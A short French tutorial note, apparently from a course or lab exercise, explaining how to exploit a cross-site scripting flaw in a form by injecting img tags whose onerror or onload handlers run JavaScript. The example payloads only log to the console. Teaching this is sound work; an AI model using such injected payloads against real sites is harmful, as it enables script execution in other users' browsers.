Comment exploiter la vulnérabilité XSS ?

Dans le formulaire, fournir une chaine de caractère comprenant une balise HTML qui déclenche du code Javascript plutôt qu'un simple code Javascript.

```html
<img src="notfound.png" onerror='console.log("error");'>
```

Il est possible d'utiliser également l'attribut `onload` avec une image la plus petite possible afin de cacher l'affichage de cette image.

```html
<img src="https://external-content.duckduckgo.com/iu/?u=https%3A%2F%2Fmobileimages.lowes.com%2Fproductimages%2F31cdd5e8-4c6b-4dd0-b4b6-567b4e0f865b%2F69491812.jpeg&f=1&nofb=1&ipt=b6b56dbbf7817324ce4c9e55ce2253039d922620bb13fcec904de10a10b48b80&ipo=images" onload='console.log("error");'>
```